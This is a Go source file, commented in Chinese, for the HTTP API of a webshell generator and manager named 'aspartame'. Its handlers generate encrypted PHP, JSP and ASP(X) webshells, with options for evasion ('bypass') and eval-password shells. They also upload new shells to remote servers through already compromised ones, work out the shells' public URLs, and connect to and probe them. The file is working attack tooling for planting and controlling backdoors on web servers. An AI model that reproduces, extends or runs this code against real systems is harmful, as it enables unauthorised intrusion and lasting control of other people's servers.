// webshell.go 是 Webshell 生成器接口（对等 web WebshellGeneratorController + GUI 的下载/一键上传/直接连接）：
// /api/webshell/{options,generate,download,upload,connect}。
package api

import (
	"context"
	"fmt"
	"log/slog"
	"net/http"
	"net/url"
	"path"
	"strings"
	"time"

	"aspartame/internal/engine"
	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/generator"
	"aspartame/internal/model"
)

type webshellRequest struct {
	Lang    string `json:"lang"`
	Encrypt string `json:"encrypt"`
	// Password 仅 PHP/EVAL 使用：生成壳的 $_POST 密码字段，默认 aspartame。
	// PHP/INPUT_EVAL 不吃密码（body 直传）。
	Password      string `json:"password"`
	XorPassword   string `json:"xorPassword"`
	HMACKeyBase64 string `json:"hmacKeyBase64"`
	Bypass        bool   `json:"bypass"`
	// X25519Impl 仅 PHP 的 ECDH/ECDH_XOR 使用（生成时选协商核心）：sodium (PHP>=7.2) / ladder (纯PHP)。
	X25519Impl string `json:"x25519Impl"`
	// JvmImpl 仅 JSP/JSPX 的 ECDH/MAGIC/MAGIC_XOR 使用：java8 (标准库) / legacy (手写)。
	JvmImpl string `json:"jvmImpl"`
	// MAGIC v3 生成结果回传（upload 用已预览源码 / connect 建卡时必须带上）。
	MagicPrimeHex string `json:"magicPrimeHex"`
	MagicRootHex  string `json:"magicRootHex"`
	MagicRootPath string `json:"magicRootPath"`

	// upload 专用
	Name     string `json:"name"`     // 已连接卡片（上传目标）
	Path     string `json:"path"`     // 远端目录
	Filename string `json:"filename"` // 可选：覆盖默认文件名
	Code     string `json:"code"`     // 可选：直接上传该源码（不重新生成，保证与预览一致）
	// ForNewCard 表示上传的是给「新卡片」用的壳：不要把 MAGIC 元数据回写到当前卡片。
	ForNewCard bool `json:"forNewCard"`
	// connect 专用
	URL   string `json:"url"`   // 部署后的 shell URL
	Group string `json:"group"` // 分组
}

func (req *webshellRequest) params() (generator.Params, error) {
	lang, err := generator.ParseLang(req.Lang)
	if err != nil {
		return generator.Params{}, err
	}
	enc, err := generator.ParseEncryptForLang(lang, req.Encrypt)
	if err != nil {
		return generator.Params{}, err
	}
	return generator.Params{
		Lang:          lang,
		Encrypt:       enc,
		Password:      req.Password,
		XorPassword:   req.XorPassword,
		HMACKeyBase64: req.HMACKeyBase64,
		Bypass:        req.Bypass,
		MagicRootPath: req.MagicRootPath,
		X25519Impl:    req.X25519Impl,
		JvmImpl:       req.JvmImpl,
	}, nil
}

// handleWebshellOptions 处理 GET /api/webshell/options。
func (s *Server) handleWebshellOptions(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		methodNotAllowed(w, http.MethodGet)
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success":      true,
		"combinations": generator.Combinations(),
	})
}

// handleWebshellGenerate 处理 POST /api/webshell/generate。
func (s *Server) handleWebshellGenerate(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	var req webshellRequest
	if err := decodeJSON(r, &req); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
		return
	}
	params, err := req.params()
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
		return
	}
	res, err := generator.Generate(params)
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success":           true,
		"code":              res.Code,
		"lang":              res.Lang,
		"langDisplay":       res.LangDisplay,
		"encrypt":           res.Encrypt,
		"encryptDisplay":    res.EncryptDisplay,
		"ext":               res.Ext,
		"filename":          res.Filename,
		"hmacKeyBase64":     res.HMACKeyBase64,
		"x25519Impl":        res.X25519Impl,
		"jvmImpl":           res.JvmImpl,
		"magicPrimeHex":     res.MagicPrimeHex,
		"magicRootHex":      res.MagicRootHex,
		"magicRootPath":     res.MagicRootPath,
		"deployLinux":       res.DeployLinux,
		"deployWindows":     res.DeployWindows,
		"deployPathLinux":   res.DeployPath,
		"deployPathWindows": res.DeployWinPath,
	})
}

// handleWebshellDownload 处理 POST /api/webshell/download（text/plain 附件）。
func (s *Server) handleWebshellDownload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	var req webshellRequest
	if err := decodeJSON(r, &req); err != nil {
		writePlain(w, http.StatusBadRequest, "生成失败: "+err.Error())
		return
	}
	params, err := req.params()
	if err != nil {
		writePlain(w, http.StatusBadRequest, "生成失败: "+err.Error())
		return
	}
	res, err := generator.Generate(params)
	if err != nil {
		writePlain(w, http.StatusBadRequest, "生成失败: "+err.Error())
		return
	}
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.Header().Set("Content-Disposition", "attachment; filename=\""+res.Filename+"\"")
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write([]byte(res.Code))
}

// handleWebshellUpload 处理 POST /api/webshell/upload：生成 + 上传到已连接卡片的远端目录（对等 GUI 一键上传）。
func (s *Server) handleWebshellUpload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.filesReady(w) {
		return
	}
	var req webshellRequest
	if err := decodeJSON(r, &req); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	params, err := req.params()
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
		return
	}
	if !generator.Supports(params.Lang, params.Encrypt) {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false,
			"message": string(params.Lang) + " 不支持加密方式 " + string(params.Encrypt),
		})
		return
	}
	// 卡片内「WebShell 上传」只允许当前 WebShell 的语言：既防误传，
	// 也保证上传后的文件能被同一张卡片继续使用。JSPX 是 JSP 的 XML 文档写法，
	// 运行时协议相同，按协议族比较。
	if cardLang, ok := generator.ResolveAgentLang(card.Type, card.URL); !ok ||
		generator.FamilyLang(cardLang) != generator.FamilyLang(params.Lang) {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false,
			"message": "语言不匹配：当前 WebShell 是 " + strings.ToUpper(strings.TrimSpace(card.Type)) +
				"，不能上传 " + string(params.Lang) + " 源码",
		})
		return
	}
	var res *generator.Result
	if strings.TrimSpace(req.Code) != "" {
		// 直接上传预览过的源码（随机化模板每次生成都不一样，重生成会与预览不一致）
		res = &generator.Result{
			Code: req.Code, Lang: params.Lang, Encrypt: params.Encrypt, HMACKeyBase64: req.HMACKeyBase64,
			X25519Impl: req.X25519Impl, JvmImpl: req.JvmImpl,
			MagicPrimeHex: req.MagicPrimeHex, MagicRootHex: req.MagicRootHex, MagicRootPath: req.MagicRootPath,
		}
	} else {
		res, err = generator.Generate(params)
		if err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]any{"success": false, "message": "生成失败: " + err.Error()})
			return
		}
	}
	filename := strings.TrimSpace(req.Filename)
	if filename == "" {
		if res.Filename != "" {
			filename = res.Filename
		} else {
			if r2, gerr := generator.Generate(params); gerr == nil {
				filename = r2.Filename
			} else {
				filename = "shell.tmp"
			}
		}
	}
	if err := validateUploadFilename(params.Lang, filename); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}

	dir := fileops.StripShellFilename(strings.TrimSpace(req.Path))
	webRoot := fileops.StripShellFilename(strings.TrimSpace(card.WebshellDir))
	// webRoot 是 guessUploadedURL 的校准基准（必须等于壳 URL 目录对应的物理
	// 目录），而卡片里缓存的旧值可能来自错误探针（如旧版 .NET MAGIC 壳传
	// 应用根、旧执行器池把壳文件路径当目录）。因此不直接信任缓存：每次上传
	// 都用 Workspace() 复探（30 秒内存缓存、手动目录即时返回），成功则以
	// 探测为准并写回纠正旧值；探测失败才回落到缓存值。
	if ws, werr := s.engine.Files().Workspace(r.Context(), card); werr == nil && strings.TrimSpace(ws) != "" {
		if v := fileops.StripShellFilename(strings.TrimSpace(ws)); v != "" {
			webRoot = v
			if v != strings.TrimSpace(card.WebshellDir) && s.store != nil {
				_ = s.store.UpdateCardWebshellDir(r.Context(), card.Name, webRoot)
				card.WebshellDir = webRoot
			}
		}
	}
	if dir == "" {
		dir = webRoot
	}
	if dir == "" {
		dir = "."
	}
	remotePath := joinRemotePath(dir, filename)
	ctx, t := s.startTransfer(r, newTransferSpec(r, fileops.KindUpload, card.Name, remotePath, int64(len(res.Code))))
	defer t.End(errTransferAbort)
	up := s.engine.Files().Upload(ctx, card, remotePath, []byte(res.Code), true, t.ProgressFunc())
	fileops.EndWith(t, up)
	verified := false
	verifyErr := ""
	if up.Success {
		if exists, err := s.engine.Files().Exists(ctx, card, remotePath); err != nil {
			verifyErr = err.Error()
		} else {
			verified = exists
		}
	}
	success := up.Success && verified
	message := up.Message
	if up.Success && !verified {
		if verifyErr != "" {
			message = "已写入但校验失败: " + verifyErr
		} else {
			message = "写入后未在目标端找到文件，上传可能被拦截"
		}
	}
	// 给新卡片用的壳不回写当前卡片的 MAGIC 元数据（否则会把源卡片的密钥/素数改坏）。
	if success && !req.ForNewCard && (res.MagicPrimeHex != "" || res.MagicRootHex != "") {
		// 上传的是新生成的 MAGIC v3 壳：把 p / ASP 链根同步回卡片，否则后续连接会因
		// magicPrimeHex 为空或链根不一致而失败。
		card.MagicPrimeHex = res.MagicPrimeHex
		card.MagicRootHex = res.MagicRootHex
		card.MagicRootPath = res.MagicRootPath
		enc := strings.TrimSpace(card.Encryptor)
		if res.HMACKeyBase64 != "" && (strings.EqualFold(enc, "MAGIC") || strings.EqualFold(enc, "MAGIC_XOR")) {
			card.HMACKeyBase64 = res.HMACKeyBase64
		}
		if err := s.store.UpdateCard(r.Context(), card, card.Name); err != nil {
			slog.Warn("webshell: 上传后回写 MAGIC 元数据失败", "card", card.Name, "err", err)
		}
	}
	remoteDir := remoteDirOf(remotePath)
	writeJSON(w, http.StatusOK, map[string]any{
		"success":        success,
		"message":        message,
		"remotePath":     remotePath,
		"remoteDir":      remoteDir,
		"verified":       verified,
		"url":            guessUploadedURL(card.URL, webRoot, remoteDir, filename),
		"filename":       filename,
		"size":           len(res.Code),
		"hmacKeyBase64":  res.HMACKeyBase64,
		"magicPrimeHex":  res.MagicPrimeHex,
		"magicRootHex":   res.MagicRootHex,
		"magicRootPath":  res.MagicRootPath,
		"lang":           res.Lang,
		"encrypt":        res.Encrypt,
		"encryptDisplay": res.EncryptDisplay,
	})
}

// validateUploadFilename 校验上传文件名与当前 WebShell 语言一致。
func validateUploadFilename(lang generator.Lang, filename string) error {
	ext := strings.ToLower(path.Ext(strings.TrimSpace(filename)))
	allowed := map[generator.Lang][]string{
		generator.LangPHP:  {".php", ".php3", ".php4", ".php5", ".php7", ".php8", ".phtml", ".phar"},
		generator.LangJSP:  {".jsp", ".jspx"},
		generator.LangJSPX: {".jspx"},
		generator.LangASP:  {".asp"},
		generator.LangASPX: {".aspx"},
		generator.LangASHX: {".ashx"},
		generator.LangASMX: {".asmx"},
	}
	list, ok := allowed[lang]
	if !ok {
		return fmt.Errorf("当前语言不支持上传: %s", lang)
	}
	for _, want := range list {
		if ext == want {
			return nil
		}
	}
	return fmt.Errorf("文件扩展名 %s 与当前 WebShell 语言 %s 不匹配", ext, lang)
}

// remoteDirOf 返回远端路径的父目录（统一正斜杠）。
func remoteDirOf(remotePath string) string {
	p := strings.ReplaceAll(strings.TrimSpace(remotePath), `\`, "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		if i == 0 {
			return "/"
		}
		return p[:i]
	}
	return "."
}

// guessUploadedURL 根据卡片 URL、壳物理目录（webRoot，已由 Workspace 验证）
// 和实际上传目录推导访问 URL。校准关系为 Dir(shellURL) <-> webRoot：
//   - 上传目录 == webRoot：URL 目录不变，只换文件名；
//   - 上传目录在 webRoot 之下：保留相对路径拼到 URL 目录之后；
//   - 上传目录是 webRoot 的祖先：按物理层级差从 URL 目录中剥掉对应段数
//     （如壳在 C:/asp/aspartame、URL 为 /aspartame/magic.aspx，文件传到
//     C:/asp 时应推得 /shell.aspx —— 老逻辑在此恒回落到壳同目录而 404）；
//   - 两者不相干：无法校准，按旧行为回落到壳同目录（前端仍可手改 URL）。
func guessUploadedURL(shellURL, webRoot, remoteDir, filename string) string {
	u, err := url.Parse(strings.TrimSpace(shellURL))
	if err != nil || u.Host == "" {
		return ""
	}
	shellPath := u.Path
	if shellPath == "" {
		shellPath = "/"
	}
	baseDir := path.Dir(shellPath)
	if baseDir == "." {
		baseDir = "/"
	}
	urlDir := baseDir

	root := normRemotePath(webRoot)
	dir := normRemotePath(remoteDir)
	if root != "" && dir != "" {
		fold := isWindowsDrivePath(root) || isWindowsDrivePath(dir)
		eq := func(a, b string) bool {
			if fold {
				return strings.EqualFold(a, b)
			}
			return a == b
		}
		hasP := func(s, prefix string) bool {
			if len(s) < len(prefix) {
				return false
			}
			if fold {
				return strings.EqualFold(s[:len(prefix)], prefix)
			}
			return strings.HasPrefix(s, prefix)
		}
		switch {
		case eq(root, dir):
			// 同目录：urlDir 不变。
		case root == "/" && strings.HasPrefix(dir, "/"):
			if rel := strings.Trim(dir, "/"); rel != "" {
				urlDir = path.Join(baseDir, rel)
			}
		case hasP(dir, root+"/"):
			if rel := dir[len(root)+1:]; rel != "" {
				urlDir = path.Join(baseDir, rel)
			}
		case dir == "/" && strings.HasPrefix(root, "/"):
			urlDir = stripURLDirSegs(baseDir, len(remotePathSegs(root)))
		case hasP(root, dir+"/"):
			urlDir = stripURLDirSegs(baseDir, len(remotePathSegs(root[len(dir)+1:])))
		}
	}
	u.Path = path.Join(urlDir, filename)
	u.RawQuery = ""
	u.Fragment = ""
	return u.String()
}

// isWindowsDrivePath 判断是否为盘符路径（C:/... 或 C:...）。
func isWindowsDrivePath(p string) bool {
	return len(p) >= 2 && p[1] == ':' && isDriveByte(p[0])
}

func isDriveByte(b byte) bool {
	return (b >= 'A' && b <= 'Z') || (b >= 'a' && b <= 'z')
}

// remotePathSegs 把远端路径按 "/" 拆成非空段（盘符路径首段为 "C:"，仅本包内相对层级差计算使用）。
func remotePathSegs(p string) []string {
	var out []string
	for _, seg := range strings.Split(strings.Trim(p, "/"), "/") {
		if seg != "" {
			out = append(out, seg)
		}
	}
	return out
}

// stripURLDirSegs 从 URL 目录中剥掉尾部 n 段（不越过根）。
func stripURLDirSegs(dir string, n int) string {
	segs := remotePathSegs(dir)
	if n <= 0 {
		return dir
	}
	if n >= len(segs) {
		return "/"
	}
	return "/" + strings.Join(segs[:len(segs)-n], "/")
}

// handleWebshellConnect 处理 POST /api/webshell/connect：根据生成的 shell 建卡片并立即测试连接（对等 GUI 一键连接）。
func (s *Server) handleWebshellConnect(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if s.store == nil {
		writeError(w, http.StatusServiceUnavailable, "no_store", "数据层未初始化")
		return
	}
	var req webshellRequest
	if err := decodeJSON(r, &req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_request", err.Error())
		return
	}
	params, err := req.params()
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	if !generator.Supports(params.Lang, params.Encrypt) {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false,
			"message": string(params.Lang) + " 不支持加密方式 " + string(params.Encrypt) + "，无法连接",
		})
		return
	}
	name := strings.TrimSpace(req.Name)
	url := strings.TrimSpace(req.URL)
	if name == "" || url == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "卡片名与 URL 必填"})
		return
	}
	ctx := r.Context()
	if _, err := s.store.GetCardByName(ctx, name); err == nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "同名卡片已存在: " + name})
		return
	}
	encryptor := string(params.Encrypt)
	// PHP 的 EVAL 是密码表单壳（@eval($_POST[password])），其它语言仍是无传参最简壳。
	card := &model.Card{
		Name: name,
		URL:  url,
		// JSPX 是 JSP 的 XML 文档写法（.jspx），服务端协议与 JSP 完全一致，
		// 建卡按 JSP 归一，执行/文件管理等链路无需区分。
		Type:          string(generator.FamilyLang(params.Lang)),
		Charset:       "UTF-8",
		Encryptor:     encryptor,
		HMACKeyBase64: req.HMACKeyBase64,
		MagicPrimeHex: req.MagicPrimeHex,
		MagicRootHex:  req.MagicRootHex,
		MagicRootPath: req.MagicRootPath,
		Group:         req.Group,
	}
	switch params.Encrypt {
	case generator.EncXOR:
		card.Password = req.XorPassword
	case generator.EncEval:
		if params.Lang == generator.LangPHP {
			pwd := strings.TrimSpace(req.Password)
			if pwd == "" {
				pwd = generator.DefaultEvalPassword
			}
			card.Password = pwd
		}
	}
	card.Normalize()
	if _, err := s.store.AddCard(ctx, card); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "建卡片失败: " + err.Error()})
		return
	}
	// 立即测试（对等 /api/test）
	probeCard, err := s.store.GetCardByName(ctx, name)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "卡片已建，但回读失败: " + err.Error()})
		return
	}
	ctxTimeout, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	res := s.engine.Probe(ctxTimeout, probeCard, engine.ExecOptions{})
	if !res.OK {
		message := "卡片已建，但连接失败"
		if res.Err != nil && res.Err.Error() != "" {
			message = "卡片已建，但连接失败：" + res.Err.Error()
		}
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": message, "created": true})
		return
	}
	osType := res.Fields["os"]
	lastOnline := time.Now().Format("2006-01-02 15:04:05")
	_ = s.store.UpdateCardRuntimeInfo(ctx, name, osType, lastOnline, "", strings.ToLower(strings.TrimSpace(res.Fields["exec"])))
	writeJSON(w, http.StatusOK, map[string]any{
		"success":        true,
		"message":        "连接成功！Aspartame 响应正常",
		"created":        true,
		"os":             osType,
		"lastOnlineTime": lastOnline,
	})
}

// writePlain 写 text/plain 响应（下载失败路径）。
func writePlain(w http.ResponseWriter, status int, body string) {
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.WriteHeader(status)
	_, _ = w.Write([]byte(body))
}
